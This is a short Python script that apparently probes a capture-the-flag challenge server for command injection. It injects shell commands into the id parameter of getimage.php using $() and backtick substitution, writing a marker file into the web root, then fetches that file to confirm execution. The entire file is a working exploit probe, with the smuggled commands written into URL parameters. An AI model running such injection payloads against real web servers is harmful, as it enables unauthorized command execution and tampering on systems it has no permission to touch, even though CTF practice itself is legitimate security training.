#!/usr/bin/env python3
import secrets
from urllib.parse import quote

import requests

ROOT = "http://challenges.ringzer0ctf.com:10327"
nonce = "codexid_" + secrets.token_hex(6)
filename = f"{nonce}.txt"
payloads = [
    f"1$(printf {nonce} > /var/www/html/{filename})",
    f"1`printf {nonce} > /var/www/html/{filename}.bt`",
]

for p in payloads:
    url = ROOT + "/getimage.php?id=" + quote(p) + "&quality=75"
    r = requests.get(url, timeout=8)
    print("probe", repr(p), "len", len(r.content))

for name in [filename, filename + ".bt"]:
    r = requests.get(ROOT + "/" + name, timeout=8)
    print("fetch", name, r.status_code, r.headers.get("content-type"), len(r.content), r.text[:120])
